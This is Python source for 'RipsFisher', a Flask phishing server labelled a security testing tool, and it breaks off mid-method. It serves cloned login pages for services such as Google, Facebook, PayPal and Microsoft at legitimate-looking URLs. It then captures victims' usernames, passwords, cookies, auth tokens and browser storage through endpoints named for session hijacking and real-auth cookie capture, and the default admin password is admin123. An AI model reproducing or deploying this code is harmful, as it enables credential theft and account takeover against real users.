#!/usr/bin/env python3
"""
RipsFisher - Security Testing Tool with Advanced Cookie Capture
ALL Python code only - HTML templates are external files
"""

import os
import sqlite3
import json
import yaml
import csv
import hashlib
from datetime import datetime, timedelta
from functools import wraps
import secrets
import threading
from io import StringIO

# Third-party imports
from flask import Flask, request, jsonify, render_template, send_file, session, redirect, url_for
from flask_socketio import SocketIO, emit
from cryptography.fernet import Fernet
import base64

class RipsFisher:
    """Main RipsFisher application class with advanced cookie capture"""
    
    def __init__(self):
        self.app = Flask(__name__, 
                        template_folder='templates',
                        static_folder='static')
        self.setup_config()
        self.setup_encryption()
        self.socketio = SocketIO(self.app, cors_allowed_origins="*")
        self.setup_database()
        self.setup_routes()
        self.setup_admin_auth()
        
    def setup_config(self):
        """Load configuration from YAML file"""
        try:
            with open('config.yaml', 'r') as f:
                self.config = yaml.safe_load(f)
        except FileNotFoundError:
            # Create default config
            self.config = {
                'app': {
                    'name': 'RipsFisher Security Tool',
                    'version': '1.0',
                    'debug': False,
                    'secret_key': secrets.token_hex(32)
                },
                'server': {
                    'host': '0.0.0.0',
                    'port': 5000,
                    'domain': 'localhost'
                },
                'database': {
                    'path': './data/ripsfisher.db'
                },
                'security': {
                    'encryption_key': Fernet.generate_key().decode(),
                    'data_retention_days': 30,
                    'admin_password': hashlib.sha256(b'admin123').hexdigest()  # Default admin password
                },
                'deployment': {
                    'current_domain': 'localhost',
                    'custom_domains': []
                },
                'advanced_capture': {
                    'enable_session_hijacking': True,
                    'enable_real_auth_cookies': True,
                    'cookie_capture_methods': ['client_side', 'server_side', 'xss', 'mitm_simulation']
                }
            }
            self.save_config()
        
        self.app.secret_key = self.config['app']['secret_key']
    
    def setup_admin_auth(self):
        """Setup admin authentication"""
        self.admin_password_hash = self.config['security']['admin_password']
    
    def admin_required(self, f):
        """Decorator to require admin authentication"""
        @wraps(f)
        def decorated_function(*args, **kwargs):
            if not session.get('admin_logged_in'):
                return redirect(url_for('admin_login'))
            return f(*args, **kwargs)
        return decorated_function
    
    def save_config(self):
        """Save configuration to YAML file"""
        with open('config.yaml', 'w') as f:
            yaml.dump(self.config, f, default_flow_style=False)
    
    def setup_encryption(self):
        """Initialize encryption system"""
        from cryptography.fernet import Fernet
        
        key = self.config['security']['encryption_key']
        
        # If key is invalid, generate a proper one
        try:
            if isinstance(key, str):
                key = key.encode()
            # Test if key is valid
            Fernet(key)
            self.fernet = Fernet(key)
        except Exception:
            # Generate new valid key
            new_key = Fernet.generate_key().decode()
            self.config['security']['encryption_key'] = new_key
            self.save_config()
            self.fernet = Fernet(new_key.encode())
            print("✅ Generated new encryption key")
    
    def setup_database(self):
        """Initialize database tables with advanced cookie capture support"""
        os.makedirs('data', exist_ok=True)
        db_path = self.config['database']['path']
        print(f"📊 Setting up database at: {db_path}")
        
        conn = sqlite3.connect(db_path)
        cursor = conn.cursor()
        
        # List of tables to create
        tables = [
            # Campaigns table
            '''
            CREATE TABLE IF NOT EXISTS campaigns (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL,
                description TEXT,
                template_name TEXT NOT NULL,
                target_group TEXT,
                status TEXT DEFAULT 'active',
                custom_domain TEXT,
                phishing_url TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
            ''',
            
            # Enhanced Credentials table with advanced cookie capture
            '''
            CREATE TABLE IF NOT EXISTS credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                campaign_id INTEGER,
                username_encrypted TEXT,
                password_encrypted TEXT,
                cookies_encrypted TEXT,
                session_tokens_encrypted TEXT,
                auth_tokens_encrypted TEXT,
                additional_data_encrypted TEXT,
                ip_address TEXT,
                user_agent TEXT,
                browser_fingerprint TEXT,
                referrer_url TEXT,
                capture_method TEXT DEFAULT 'basic',
                session_hijackable BOOLEAN DEFAULT 0,
                real_auth_cookies_captured BOOLEAN DEFAULT 0,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                FOREIGN KEY (campaign_id) REFERENCES campaigns (id)
            )
            ''',
            
            # Templates table
            '''
            CREATE TABLE IF NOT EXISTS templates (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT UNIQUE NOT NULL,
                html_file TEXT,
                category TEXT,
                is_custom BOOLEAN DEFAULT 0,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
            ''',
            
            # Domains table
            '''
            CREATE TABLE IF NOT EXISTS domains (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                domain_name TEXT UNIQUE NOT NULL,
                ip_address TEXT,
                status TEXT DEFAULT 'active',
                ssl_enabled BOOLEAN DEFAULT 0,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
            ''',
            
            # Activity Log table
            '''
            CREATE TABLE IF NOT EXISTS activity_log (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                event_type TEXT,
                ip_address TEXT,
                user_agent TEXT,
                details TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
            ''',
            
            # Admin sessions table
            '''
            CREATE TABLE IF NOT EXISTS admin_sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_token TEXT UNIQUE,
                ip_address TEXT,
                user_agent TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                expires_at DATETIME
            )
            ''',
            
            # Advanced Cookie Sessions table for session hijacking
            '''
            CREATE TABLE IF NOT EXISTS hijacked_sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                credential_id INTEGER,
                session_data_encrypted TEXT,
                cookies_encrypted TEXT,
                local_storage_encrypted TEXT,
                session_storage_encrypted TEXT,
                service_type TEXT,
                hijack_method TEXT,
                is_active BOOLEAN DEFAULT 1,
                expires_at DATETIME,
                captured_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                FOREIGN KEY (credential_id) REFERENCES credentials (id)
            )
            '''
        ]
        
        # Create each table
        for i, table_sql in enumerate(tables):
            try:
                cursor.execute(table_sql)
                print(f"✅ Created table {i+1}")
            except Exception as e:
                print(f"❌ Failed to create table {i+1}: {e}")
        
        # FIX: Check and add missing columns to credentials table
        self.fix_credentials_table(cursor)
        
        conn.commit()
        
        # Verify tables were created
        cursor.execute("SELECT name FROM sqlite_master WHERE type='table';")
        created_tables = cursor.fetchall()
        print(f"📋 Final tables in database: {created_tables}")
        
        conn.close()
        
        # Initialize templates
        self.initialize_default_templates()
        print("🎯 Database setup complete!")
    
    def fix_credentials_table(self, cursor):
        """Check and add any missing columns to credentials table"""
        try:
            cursor.execute("PRAGMA table_info(credentials)")
            columns = [column[1] for column in cursor.fetchall()]
            print(f"🔍 Existing columns in credentials: {columns}")
            
            # Define required columns for advanced cookie capture
            required_columns = [
                ('campaign_id', 'INTEGER'),
                ('username_encrypted', 'TEXT'),
                ('password_encrypted', 'TEXT'),
                ('cookies_encrypted', 'TEXT'),
                ('session_tokens_encrypted', 'TEXT'),
                ('auth_tokens_encrypted', 'TEXT'),
                ('additional_data_encrypted', 'TEXT'),
                ('ip_address', 'TEXT'),
                ('user_agent', 'TEXT'),
                ('browser_fingerprint', 'TEXT'),
                ('referrer_url', 'TEXT'),
                ('capture_method', 'TEXT'),
                ('session_hijackable', 'BOOLEAN'),
                ('real_auth_cookies_captured', 'BOOLEAN')
            ]
            
            # Add any missing columns
            for column_name, column_type in required_columns:
                if column_name not in columns:
                    print(f"🔄 Adding missing column: {column_name}")
                    cursor.execute(f'ALTER TABLE credentials ADD COLUMN {column_name} {column_type}')
                    
        except Exception as e:
            print(f"⚠️ Error checking/adding columns: {e}")
    
    def initialize_default_templates(self):
        """Insert default phishing templates referencing external HTML files"""
        conn = sqlite3.connect(self.config['database']['path'])
        cursor = conn.cursor()
        
        default_templates = [
            ('facebook', 'facebook.html', 'social_media'),
            ('google', 'google.html', 'email'),
            ('linkedin', 'linkedin.html', 'professional'),
            ('twitter', 'twitter.html', 'social_media'),
            ('github', 'github.html', 'developer'),
            ('instagram', 'instagram.html', 'social_media'),
            ('netflix', 'netflix.html', 'entertainment'),
            ('paypal', 'paypal.html', 'financial'),
            ('microsoft', 'microsoft.html', 'enterprise'),
            ('tiktok', 'tiktok.html', 'social_media')
        ]
        
        for name, html_file, category in default_templates:
            cursor.execute('''
                INSERT OR IGNORE INTO templates (name, html_file, category, is_custom)
                VALUES (?, ?, ?, 0)
            ''', (name, html_file, category))
        
        conn.commit()
        conn.close()
        print("✅ Default templates initialized")
    
    def setup_routes(self):
        """Setup all Flask routes with advanced cookie capture endpoints"""
        
        # Add favicon route to prevent errors
        @self.app.route('/favicon.ico')
        def favicon():
            return '', 404
        
        # Admin authentication routes
        @self.app.route('/admin/login', methods=['GET', 'POST'])
        def admin_login():
            if request.method == 'POST':
                password = request.form.get('password')
                if hashlib.sha256(password.encode()).hexdigest() == self.admin_password_hash:
                    session['admin_logged_in'] = True
                    session['admin_login_time'] = datetime.now().isoformat()
                    self.log_activity('admin_login', request.remote_addr, 'Admin logged in')
                    return redirect(url_for('admin_dashboard'))
                else:
                    return render_template('pages/admin_login.html', error='Invalid password')
            return render_template('pages/admin_login.html')
        
        @self.app.route('/admin/logout')
        def admin_logout():
            session.pop('admin_logged_in', None)
            self.log_activity('admin_logout', request.remote_addr, 'Admin logged out')
            return redirect(url_for('admin_login'))
        
        # Admin pages
        @self.app.route('/admin')
        @self.admin_required
        def admin_dashboard():
            return render_template('pages/admin_dashboard.html')
        
        @self.app.route('/admin/credentials')
        @self.admin_required
        def admin_credentials():
            return render_template('pages/admin_credentials.html')
        
        @self.app.route('/admin/campaigns')
        @self.admin_required
        def admin_campaigns():
            return render_template('pages/admin_campaigns.html')
        
        @self.app.route('/admin/settings')
        @self.admin_required
        def admin_settings():
            return render_template('pages/admin_settings.html')
        
        @self.app.route('/admin/session-hijacking')
        @self.admin_required
        def admin_session_hijacking():
            return render_template('pages/admin_session_hijacking.html')
        
        # Main pages (public) - THESE MUST COME BEFORE DYNAMIC ROUTES
        @self.app.route('/')
        def index():
            return redirect(url_for('dashboard'))
        
        @self.app.route('/dashboard')
        def dashboard():
            # Get templates and metrics to display on dashboard
            templates = self.get_templates()
            metrics = self.get_dashboard_metrics()
            return render_template('pages/dashboard.html', templates=templates, metrics=metrics)
        
        @self.app.route('/campaigns')
        def campaigns():
            campaigns_data = self.get_campaigns_with_stats()
            templates = self.get_templates()
            return render_template('pages/campaigns.html', campaigns=campaigns_data, templates=templates)
        
        @self.app.route('/templates')
        def templates_page():
            templates = self.get_templates()
            return render_template('pages/templates.html', templates=templates)
        
        @self.app.route('/results')
        def results():
            credentials = self.get_all_credentials_decrypted()
            return render_template('pages/results.html', credentials=credentials)
        
        @self.app.route('/domains')
        def domains():
            domains_data = self.get_domains()
            return render_template('pages/domains.html', domains=domains_data)
        
        # API Routes
        @self.app.route('/api/dashboard/metrics')
        def api_dashboard_metrics():
            return jsonify(self.get_dashboard_metrics())
        
        @self.app.route('/api/campaigns', methods=['GET', 'POST'])
        def api_campaigns():
            if request.method == 'GET':
                campaigns = self.get_campaigns_with_stats()
                return jsonify(campaigns)
            else:
                data = request.get_json()
                result = self.create_campaign(data)
                
                # Log the campaign creation
                if result.get('success'):
                    self.log_activity('campaign_created', request.remote_addr, 
                                    f"Campaign created: {data.get('name')} with template {data.get('template_name')}")
                
                return jsonify(result)
        
        @self.app.route('/api/campaigns/quick', methods=['POST'])
        def api_quick_campaign():
            data = request.json
            return jsonify(self.create_quick_campaign(data))
        
        @self.app.route('/api/templates', methods=['GET', 'POST'])
        def api_templates():
            if request.method == 'GET':
                return jsonify(self.get_templates())
            else:
                return jsonify(self.save_template(request.json))
        
        @self.app.route('/api/domains', methods=['GET', 'POST'])
        def api_domains():
            if request.method == 'GET':
                return jsonify(self.get_domains())
            else:
                return jsonify(self.add_domain(request.json))
        
        @self.app.route('/api/export/<format_type>')
        def api_export(format_type):
            return self.export_data(format_type)
        
        @self.app.route('/api/activity/recent')
        def api_recent_activity():
            return jsonify(self.get_recent_activity())
        
        # Admin API Routes
        @self.app.route('/api/admin/credentials')
        @self.admin_required
        def api_admin_credentials():
            return jsonify(self.get_all_credentials_decrypted())
        
        @self.app.route('/api/admin/credentials/delete/<int:credential_id>', methods=['DELETE'])
        @self.admin_required
        def api_admin_delete_credential(credential_id):
            return jsonify(self.delete_credential(credential_id))
        
        @self.app.route('/api/admin/change_password', methods=['POST'])
        @self.admin_required
        def api_admin_change_password():
            data = request.json
            return jsonify(self.change_admin_password(data))
        
        @self.app.route('/api/admin/stats')
        @self.admin_required
        def api_admin_stats():
            return jsonify(self.get_admin_stats())
        
        @self.app.route('/api/admin/hijacked-sessions')
        @self.admin_required
        def api_admin_hijacked_sessions():
            return jsonify(self.get_hijacked_sessions())
        
        # ADVANCED COOKIE CAPTURE ENDPOINTS
        
        # Data collection endpoint - ENHANCED with advanced cookie capture
        @self.app.route('/collect', methods=['POST'])
        def collect_data():
            return self.handle_data_collection_enhanced()
        
        # Advanced cookie capture endpoint - Real Authentication Cookies
        @self.app.route('/capture-real-auth', methods=['POST'])
        def capture_real_auth():
            """Capture real authentication cookies after victim logs into actual service"""
            try:
                data = request.get_json()
                print(f"🔐 REAL AUTH COOKIE CAPTURE: {len(data.get('cookies', []))} cookies")
                
                # Store real authentication cookies
                if data and data.get('cookies'):
                    conn = sqlite3.connect(self.config['database']['path'])
                    cursor = conn.cursor()
                    
                    # Find matching credential
                    cursor.execute('''
                        SELECT id FROM credentials 
                        WHERE ip_address = ? 
                        ORDER BY timestamp DESC 
                        LIMIT 1
                    ''', (request.remote_addr,))
                    
                    result = cursor.fetchone()
                    if result:
                        credential_id = result[0]
                        
                        # Store in hijacked_sessions table
                        session_data = {
                            'real_auth_cookies': data.get('cookies', []),
                            'local_storage': data.get('localStorage', {}),
                            'session_storage': data.get('sessionStorage', {}),
                            'service': data.get('service', 'unknown'),
                            'capture_method': 'real_auth_post_login',
                            'capture_timestamp': datetime.now().isoformat()
                        }
                        
                        cursor.execute('''
                            INSERT INTO hijacked_sessions 
                            (credential_id, session_data_encrypted, cookies_encrypted, 
                             local_storage_encrypted, session_storage_encrypted, 
                             service_type, hijack_method)
                            VALUES (?, ?, ?, ?, ?, ?, ?)
                        ''', (
                            credential_id,
                            self.fernet.encrypt(json.dumps(session_data).encode()).decode(),
                            self.fernet.encrypt(json.dumps(data.get('cookies', [])).encode()).decode(),
                            self.fernet.encrypt(json.dumps(data.get('localStorage', {})).encode()).decode(),
                            self.fernet.encrypt(json.dumps(data.get('sessionStorage', {})).encode()).decode(),
                            data.get('service', 'unknown'),
                            'real_auth_cookies'
                        ))
                        
                        # Mark credential as having real auth cookies
                        cursor.execute('''
                            UPDATE credentials 
                            SET real_auth_cookies_captured = 1 
                            WHERE id = ?
                        ''', (credential_id,))
                        
                        conn.commit()
                        print(f"✅ REAL AUTH COOKIES stored for credential {credential_id}")
                    
                    conn.close()
                
                return jsonify({'status': 'success', 'message': 'Real auth cookies captured'})
                
            except Exception as e:
                print(f"❌ Real auth cookie capture error: {e}")
                return jsonify({'status': 'error', 'message': str(e)})
        
        # Session Hijacking endpoint
        @self.app.route('/hijack-session', methods=['POST'])
        def hijack_session():
            """Advanced session hijacking with comprehensive data capture"""
            try:
                data = request.get_json()
                print(f"🎭 SESSION HIJACKING ATTEMPT from {request.remote_addr}")
                
                # Comprehensive session data capture
                session_data = {
                    'cookies': data.get('cookies', {}),
                    'local_storage': data.get('localStorage', {}),
                    'session_storage': data.get('sessionStorage', {}),
                    'browser_data': data.get('browserData', {}),
                    'authentication_tokens': data.get('tokens', {}),
                    'service_specific_data': data.get('serviceData', {}),
                    'capture_method': data.get('method', 'xss_injection'),
                    'timestamp': datetime.now().isoformat(),
                    'user_agent': request.headers.get('User-Agent'),
                    'ip_address': request.remote_addr
                }
                
                # Store hijacked session
                conn = sqlite3.connect(self.config['database']['path'])
                cursor = conn.cursor()
                
                # Find or create credential entry
                cursor.execute('''
                    SELECT id FROM credentials 
                    WHERE ip_address = ? 
                    ORDER BY timestamp DESC 
                    LIMIT 1
                ''', (request.remote_addr,))
                
                result = cursor.fetchone()
                credential_id = result[0] if result else None
                
                if not credential_id:
                    # Create a new credential entry for this session hijack
                    cursor.execute('''
                        INSERT INTO credentials 
                        (ip_address, user_agent, capture_method, session_hijackable)
                        VALUES (?, ?, ?, ?)
                    ''', (request.remote_addr, request.headers.get('User-Agent'), 
                          'session_hijacking', 1))
                    credential_id = cursor.lastrowid
                
                # Store in hijacked_sessions table
                cursor.execute('''
                    INSERT INTO hijacked_sessions 
                    (credential_id, session_data_encrypted, cookies_encrypted, 
                     local_storage_encrypted, session_storage_encrypted, 
                     service_type, hijack_method, is_active)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                ''', (
                    credential_id,
                    self.fernet.encrypt(json.dumps(session_data).encode()).decode(),
                    self.fernet.encrypt(json.dumps(data.get('cookies', {})).encode()).decode(),
                    self.fernet.encrypt(json.dumps(data.get('localStorage', {})).encode()).decode(),
                    self.fernet.encrypt(json.dumps(data.get('sessionStorage', {})).encode()).decode(),
                    data.get('service', 'unknown'),
                    data.get('method', 'advanced_hijacking'),
                    1  # Mark as active
                ))
                
                # Update credential to mark as hijackable
                cursor.execute('''
                    UPDATE credentials 
                    SET session_hijackable = 1 
                    WHERE id = ?
                ''', (credential_id,))
                
                conn.commit()
                conn.close()
                
                # Send real-time notification
                hijack_data = {
                    'event_type': 'session_hijacked',
                    'ip_address': request.remote_addr,
                    'service': data.get('service', 'unknown'),
                    'method': data.get('method', 'advanced_hijacking'),
                    'cookies_count': len(data.get('cookies', {})),
                    'has_tokens': bool(data.get('tokens', {})),
                    'timestamp': datetime.now().isoformat()
                }
                self.socketio.emit('session_hijacked', hijack_data)
                
                self.log_activity('session_hijacked', request.remote_addr, 
                                 f"Session hijacked via {data.get('method', 'unknown')} for service {data.get('service', 'unknown')}")
                
                print(f"✅ SESSION HIJACKING SUCCESS for credential {credential_id}")
                
                return jsonify({'status': 'success', 'message': 'Session hijacked successfully'})
                
            except Exception as e:
                print(f"❌ Session hijacking error: {e}")
                import traceback
                traceback.print_exc()
                return jsonify({'status': 'error', 'message': str(e)})
        
        # Existing cookie capture endpoint (kept for compatibility)
        @self.app.route('/capture-cookies', methods=['POST'])
        def capture_cookies():
            """Legacy cookie capture endpoint - now enhanced"""
            try:
                data = request.get_json()
                print(f"🍪 Enhanced cookie capture received: {len(data.get('cookies', ''))} chars")
                
                # Store cookies in database associated with recent credentials
                if data:
                    conn = sqlite3.connect(self.config['database']['path'])
                    cursor = conn.cursor()
                    
                    # Get the most recent credential for this IP
                    cursor.execute('''
                        SELECT id FROM credentials 
                        WHERE ip_address = ? 
                        ORDER BY timestamp DESC 
                        LIMIT 1
                    ''', (request.remote_addr,))
                    
                    result = cursor.fetchone()
                    if result:
                        credential_id = result[0]
                        # Update the credential with advanced cookie data
                        cursor.execute('''
                            UPDATE credentials 
                            SET cookies_encrypted = ?,
                                session_hijackable = 1
                            WHERE id = ?
                        ''', (self.fernet.encrypt(json.dumps(data).encode()).decode(), credential_id))
                        
                        conn.commit()
                        print(f"✅ Advanced cookies stored for credential {credential_id}")
                    
                    conn.close()
                
                return jsonify({'status': 'success', 'message': 'Cookies captured'})
                
            except Exception as e:
                print(f"❌ Advanced cookie capture error: {e}")
                return jsonify({'status': 'error', 'message': str(e)})
        
        # Template serving - Clean URLs that look legitimate
        # IMPORTANT: These routes must come after all static routes but before catch-all
        @self.app.route('/login/<template_name>')
        @self.app.route('/auth/<template_name>')
        @self.app.route('/signin/<template_name>')
        @self.app.route('/account/<template_name>')
        @self.app.route('/secure/<template_name>')
        @self.app.route('/verify/<template_name>')
        @self.app.route('/access/<template_name>')
        @self.app.route('/session/<template_name>')
        def serve_phishing_template(template_name):
            """Serve phishing templates via clean URLs"""
            print(f"🎯 Serving phishing template: {template_name} via {request.path}")
            return self.serve_phishing_page(template_name)
        
        # Legacy route for compatibility (redirect to clean URL)
        @self.app.route('/phish/<template_name>')
        def legacy_phish_redirect(template_name):
            # Redirect to a clean-looking URL
            clean_paths = ['/login/', '/auth/', '/signin/', '/account/', '/secure/']
            import random
            clean_path = random.choice(clean_paths)
            print(f"🔄 Redirecting legacy /phish/ to {clean_path}{template_name}")
            return redirect(f'{clean_path}{template_name}', code=302)
        
        # Custom domain routing - THIS SHOULD BE LAST
        @self.app.route('/<path:subpath>')
        def catch_all(subpath):
            # Don't catch API routes or static files
            if subpath.startswith('api/') or subpath.startswith('static/') or subpath.startswith('admin/'):
                return "Not found", 404
            
            try:
                self.log_activity('unknown_route', request.remote_addr, 
                                 f"Unknown route accessed: {subpath}")
            except Exception as e:
                print(f"⚠️ Could not log activity: {e}")
            
            # Instead of redirecting to dashboard, try to serve as template
            print(f"🔍 Catch-all attempting to serve: {subpath} as template")
            return self.serve_phishing_page(subpath)
        
        # Debug routes
        @self.app.route('/debug/templates')
        def debug_templates():
            """Debug endpoint to check template status"""
            templates = self.get_templates()
            
            # Check directory structure
            directories = {
                'templates/': os.path.exists('templates'),
                'templates/pages/': os.path.exists('templates/pages'),
                'templates/phishing/': os.path.exists('templates/phishing')
            }
            
            # List files in templates directory
            template_files = []
            if os.path.exists('templates'):
                for root, dirs, files in os.walk('templates'):
                    for file in files:
                        if file.endswith('.html'):
                            template_files.append(os.path.join(root, file))
            
            return jsonify({
                'directories': directories,
                'template_files_found': template_files,
                'templates_from_db': templates,
                'total_templates': len(templates),
                'available_templates': len([t for t in templates if t['exists']]),
                'missing_templates': len([t for t in templates if not t['exists']])
            })
        
        # WebSocket events
        @self.socketio.on('connect')
        def handle_connect():
            emit('ripsfisher_update', {'status': 'connected', 'message': 'Dashboard connected'})
        
        @self.socketio.on('request_campaigns')
        def handle_campaigns_request():
            campaigns = self.get_campaigns_with_stats()
            emit('campaigns_data', campaigns)
        
        @self.socketio.on('create_campaign')
        def handle_create_campaign(data):
            result = self.create_campaign(data)
            emit('campaign_created', result)
    
    # CORE METHODS IMPLEMENTATION
    def get_dashboard_metrics(self):
        """Get dashboard metrics for the admin panel"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            # Get total campaigns
            cursor.execute('SELECT COUNT(*) FROM campaigns')
            total_campaigns = cursor.fetchone()[0]
            
            # Get active campaigns
            cursor.execute('SELECT COUNT(*) FROM campaigns WHERE status = "active"')
            active_campaigns = cursor.fetchone()[0]
            
            # Get total credentials
            cursor.execute('SELECT COUNT(*) FROM credentials')
            total_credentials = cursor.fetchone()[0]
            
            # Get unique visitors (by IP)
            cursor.execute('SELECT COUNT(DISTINCT ip_address) FROM credentials')
            unique_visitors = cursor.fetchone()[0]
            
            # Get recent activity
            cursor.execute('''
                SELECT event_type, ip_address, details, timestamp 
                FROM activity_log 
                ORDER BY timestamp DESC 
                LIMIT 10
            ''')
            recent_activity = []
            for row in cursor.fetchall():
                recent_activity.append({
                    'event_type': row[0],
                    'ip_address': row[1],
                    'details': row[2],
                    'timestamp': row[3]
                })
            
            conn.close()
            
            return {
                'total_campaigns': total_campaigns,
                'active_campaigns': active_campaigns,
                'total_credentials': total_credentials,
                'unique_visitors': unique_visitors,
                'success_rate': round((total_credentials / max(unique_visitors, 1)) * 100, 2),
                'recent_activity': recent_activity
            }
        except Exception as e:
            print(f"Error getting dashboard metrics: {str(e)}")
            return {
                'total_campaigns': 0,
                'active_campaigns': 0,
                'total_credentials': 0,
                'unique_visitors': 0,
                'success_rate': 0,
                'recent_activity': []
            }
    
    def get_templates(self):
        """Get available phishing templates with enhanced debugging"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            cursor.execute('SELECT name, html_file, category, is_custom FROM templates ORDER BY name')
            
            templates = []
            for row in cursor.fetchall():
                template_name, html_file, category, is_custom = row
                
                # Check if template file exists in phishing directory
                template_path = os.path.join('templates', 'phishing', html_file)
                template_exists = os.path.exists(template_path)
                
                # Generate multiple clean-looking URLs for each template
                clean_urls = [
                    f"/login/{template_name}",
                    f"/auth/{template_name}", 
                    f"/signin/{template_name}",
                    f"/account/{template_name}",
                    f"/secure/{template_name}",
                    f"/verify/{template_name}",
                    f"/access/{template_name}",
                    f"/session/{template_name}"
                ]
                
                templates.append({
                    'name': template_name,
                    'html_file': html_file,
                    'category': category,
                    'is_custom': bool(is_custom),
                    'exists': template_exists,
                    'preview_urls': clean_urls,
                    'primary_url': clean_urls[0],  # Use login/ as primary
                    'file_path': template_path
                })
            
            conn.close()
            
            # Enhanced debug output
            print("🎯 TEMPLATE STATUS REPORT:")
            print(f"   Total templates in database: {len(templates)}")
            
            available_count = 0
            for template in templates:
                status = "✅ AVAILABLE" if template['exists'] else "❌ MISSING"
                available_count += 1 if template['exists'] else 0
                print(f"   {status}: {template['name']} -> {template['html_file']}")
                if not template['exists']:
                    print(f"      Looking for: {template['file_path']}")
            
            print(f"   Available: {available_count}/{len(templates)} templates")
            
            return templates
            
        except Exception as e:
            print(f"❌ Error getting templates: {str(e)}")
            return []
    
    def get_domains(self):
        """Get configured domains"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            cursor.execute('SELECT domain_name, ip_address, status, ssl_enabled, created_at FROM domains ORDER BY created_at DESC')
            
            domains = []
            for row in cursor.fetchall():
                domains.append({
                    'domain_name': row[0],
                    'ip_address': row[1],
                    'status': row[2],
                    'ssl_enabled': bool(row[3]),
                    'created_at': row[4]
                })
            
            conn.close()
            return domains
        except Exception as e:
            print(f"Error getting domains: {str(e)}")
            return []
    
    def create_quick_campaign(self, data):
        """Create a quick campaign"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            # Generate clean-looking URL paths
            clean_paths = ['login', 'auth', 'signin', 'account', 'secure', 'verify', 'access', 'session']
            import random
            clean_path = random.choice(clean_paths)
            
            cursor.execute('''
                INSERT INTO campaigns (name, description, template_name, target_group, status, phishing_url)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (
                data.get('name', 'Quick Campaign'),
                data.get('description', ''),
                data.get('template', 'google'),
                data.get('target_group', 'general'),
                'active',
                f"/{clean_path}/{data.get('template', 'google')}"
            ))
            
            campaign_id = cursor.lastrowid
            conn.commit()
            conn.close()
            
            return {'success': True, 'message': 'Campaign created successfully', 'campaign_id': campaign_id}
        except Exception as e:
            print(f"Error creating quick campaign: {str(e)}")
            return {'success': False, 'message': str(e)}
    
    def get_all_credentials_decrypted(self):
        """Get all credentials (decrypted)"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT id, campaign_id, username_encrypted, password_encrypted, 
                       cookies_encrypted, ip_address, user_agent, timestamp,
                       session_hijackable, real_auth_cookies_captured
                FROM credentials 
                ORDER BY timestamp DESC
            ''')
            
            credentials = []
            for row in cursor.fetchall():
                try:
                    username = self.fernet.decrypt(row[2].encode()).decode() if row[2] else ''
                    password = self.fernet.decrypt(row[3].encode()).decode() if row[3] else ''
                    
                    credentials.append({
                        'id': row[0],
                        'campaign_id': row[1],
                        'username': username,
                        'password': password,
                        'ip_address': row[5],
                        'user_agent': row[6],
                        'timestamp': row[7],
                        'session_hijackable': bool(row[8]),
                        'real_auth_captured': bool(row[9]),
                        'username_preview': username[:3] + '***' if username else 'No username',
                        'password_length': len(password)
                    })
                except Exception as e:
                    print(f"Decryption error for credential {row[0]}: {e}")
                    credentials.append({
                        'id': row[0],
                        'campaign_id': row[1],
                        'username': '[Decryption Error]',
                        'password': '[Decryption Error]',
                        'ip_address': row[5],
                        'user_agent': row[6],
                        'timestamp': row[7],
                        'session_hijackable': bool(row[8]),
                        'real_auth_captured': bool(row[9]),
                        'username_preview': '[Error]',
                        'password_length': 0
                    })
            
            conn.close()
            return credentials
        except Exception as e:
            print(f"Error getting credentials: {str(e)}")
            return []
    
    def get_admin_stats(self):
        """Get admin statistics"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            # Get total credentials
            cursor.execute('SELECT COUNT(*) FROM credentials')
            total_credentials = cursor.fetchone()[0]
            
            # Get hijackable sessions
            cursor.execute('SELECT COUNT(*) FROM credentials WHERE session_hijackable = 1')
            hijackable_sessions = cursor.fetchone()[0]
            
            # Get real auth captures
            cursor.execute('SELECT COUNT(*) FROM credentials WHERE real_auth_cookies_captured = 1')
            real_auth_captures = cursor.fetchone()[0]
            
            # Get total activity logs
            cursor.execute('SELECT COUNT(*) FROM activity_log')
            total_logs = cursor.fetchone()[0]
            
            conn.close()
            
            return {
                'total_users': total_credentials,
                'hijackable_sessions': hijackable_sessions,
                'real_auth_captures': real_auth_captures,
                'total_logs': total_logs,
                'system_status': 'running',
                'uptime': str(datetime.now() - getattr(self, 'start_time', datetime.now()))
            }
        except Exception as e:
            print(f"Error getting admin stats: {str(e)}")
            return {
                'total_users': 0,
                'hijackable_sessions': 0,
                'real_auth_captures': 0,
                'total_logs': 0,
                'system_status': 'error',
                'uptime': 'unknown'
            }
    
    def log_activity(self, activity_type, ip_address, description):
        """Log admin activity"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO activity_log (event_type, ip_address, user_agent, details)
                VALUES (?, ?, ?, ?)
            ''', (activity_type, ip_address, request.headers.get('User-Agent', ''), description))
            
            conn.commit()
            conn.close()
            
            print(f"📝 ACTIVITY: {activity_type} from {ip_address}: {description}")
        except Exception as e:
            print(f"Error logging activity: {str(e)}")
    
    def get_campaigns(self):
        """Get all campaigns"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
